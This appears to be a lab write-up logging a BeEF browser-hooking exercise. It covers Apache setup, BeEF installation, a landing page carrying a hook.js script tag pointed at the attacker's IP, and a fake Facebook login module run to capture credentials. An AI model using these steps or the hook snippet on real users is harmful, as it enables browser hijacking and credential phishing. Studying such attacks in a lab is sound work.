# Project Log — BeEF Hooking Lab (Step-by-step)
---

## Summary (one-line)
Installed Apache → created and hosted `index.html` → installed and launched BeEF → added BeEF hook to `index.html` → opened the page in victim browser → observed hooked browser in BeEF UI → executed a social-engineering module (fake FB login).

---

## Lab Notes: environment
- Attacker VM IP used in this log: `10.161.248.133` (use your lab IP instead)
- Files / screenshots in my environment: `docs/images/Screenshot_11-Sep_20-04-51_9134.png`, `docs/images/Screenshot_11-Sep_20-05-22_31586.png`, `docs/images/Screenshot_11-Sep_20-06-47_12088.png`

---

# Step-by-step log

### Step 1 — Install Apache2 (web server)
**Command(s) run:**
```bash
sudo apt update
sudo apt install -y apache2
sudo systemctl enable --now apache2
sudo systemctl status apache2
```

**What I expected:** Apache2 service started and serving files from `/var/www/html`.

**What I saw (evidence):** Apache service active and responding.

**Screenshot:** `docs/images/Screenshot_11-Sep_20-04-51_9134.png`

**Notes / next:** copied `index.html` to `/var/www/html/index.html` and adjusted file ownership so Apache could serve it.

```bash
sudo cp index.html /var/www/html/index.html
sudo chown www-data:www-data /var/www/html/index.html
# Verify from attacker host
curl -I http://10.161.248.133/
```

---

### Step 2 — Create `index.html` (landing page)
**What I created:** A dark-themed landing page named `index.html` (this page will later include the BeEF hook). The initial test page simply confirmed Apache serving HTML correctly.

**File placed at:** `/var/www/html/index.html`

**Command(s) run:**
```bash
# (on attacker)
sudo nano /var/www/html/index.html
# paste HTML content and save
sudo chown www-data:www-data /var/www/html/index.html
```

**What I verified:** Accessing `http://10.161.248.133/` from the victim browser shows the landing page.

**Screenshot:** `docs/images/Screenshot_11-Sep_20-04-51_9134.png` (same screenshot shows landing page served)

---

### Step 3 — Install BeEF (Browser Exploitation Framework)
**Commands used (from source):**
```bash
cd /opt
sudo git clone https://github.com/beefproject/beef.git
cd beef
sudo gem install bundler
sudo bundle install
```

If `bundle install` fails, I used:
```bash
sudo apt install -y ruby-dev build-essential libsqlite3-dev zlib1g-dev
sudo bundle install
```

**What I configured:** Edited `config.yaml` to set `beef.http_host: "0.0.0.0"` and `beef.http_port: "3000"`, and `beef.public: "http://10.161.248.133:3000"`.

**What I expected:** BeEF listens on port 3000 and UI is accessible at `http://10.161.248.133:3000/ui/panel`.

**Notes:** On Kali, you can also install the `beef-xss` package and start via systemd.

---

### Step 4 — Start BeEF and verify UI
**Commands run (from BeEF folder):**
```bash
# start beef (run as non-root user preferred)
sudo ./beef
# or: ruby beef
```

**What I saw:** BeEF started; I opened the control panel in a browser at `http://10.161.248.133:3000/ui/panel` and saw the UI load.

**Screenshot:** `docs/images/Screenshot_11-Sep_20-06-47_12088.png` (shows BeEF control panel)

**Notes:** Default credentials may be `beef:beef`—if prompted log in and then change the password in config.

---

### Step 5 — Add BeEF hook to `index.html`
**What I changed:** Inserted the BeEF hook `<script src="http://10.161.248.133:3000/hook.js"></script>` into `/var/www/html/index.html` before `</body>`.

**Example snippet:**
```html
<!-- BeEF hook (replace host:port with your BeEF server) -->
<script src="http://10.161.248.133:3000/hook.js"></script>
</body>
</html>
```

**Commands run:**
```bash
sudo nano /var/www/html/index.html
# paste hook and save
sudo chown www-data:www-data /var/www/html/index.html
```

**What I expected:** When a victim opens the page, their browser will request `/hook.js` and become a hooked browser in BeEF.

**Troubleshooting note:** If the page is served over HTTPS but BeEF is HTTP, modern browsers will block the hook due to mixed-content. For lab simplicity, serve both over HTTP or set up HTTPS for both.

---

### Step 6 — Open the landing page from victim browser (trigger hook)
**Action:** On the victim machine/browser, visited `http://10.161.248.133/` (the landing page with hook).

**What I expected:** The victim browser downloads `hook.js` and BeEF registers the hooked browser.

**What I saw:** The BeEF UI updated with an Online Browser entry under **Hooked Browsers**.

**Screenshot:** `docs/images/Screenshot_11-Sep_20-06-47_12088.png` (shows the hooked browser entry)

---

### Step 7 — Run a BeEF module: fake Facebook login (social-engineering)
**Action in UI:** From the BeEF control panel -> Modules -> Social Engineering -> choose "Facebook Login" (or similar) and execute it against the hooked browser.

**What I expected:** The hooked browser sees a popup that mimics Facebook login and may enter credentials (demonstration only) which are then shown in BeEF module output.

**What I saw (evidence):** The victim browser displayed the fake login popup and the BeEF UI recorded the module output (captured credentials / alert). See screenshot.

**Screenshots:**
- Popup on victim browser: `docs/images/Screenshot_11-Sep_20-05-22_31586.png`
- BeEF module results showing returned data: `docs/images/Screenshot_11-Sep_20-06-47_12088.png`

**Important:** Do not capture or use real accounts — this was a lab demonstration using test data.

---

### Step 8 — Clean up (recommended)
After the demo, stop BeEF and Apache, and remove any test pages or logs if necessary for your environment.

```bash
# stop services
sudo systemctl stop apache2
# stop beef by terminating process or ctrl-c in the terminal where it runs
```

---

# Appendix: Suggested file structure for your Git repo
```
README.md
docs/
  images/
    Screenshot_11-Sep_20-04-51_9134.png
    Screenshot_11-Sep_20-05-22_31586.png
    Screenshot_11-Sep_20-06-47_12088.png
index.html
scripts/
  install-beef.sh    # optional automation script
```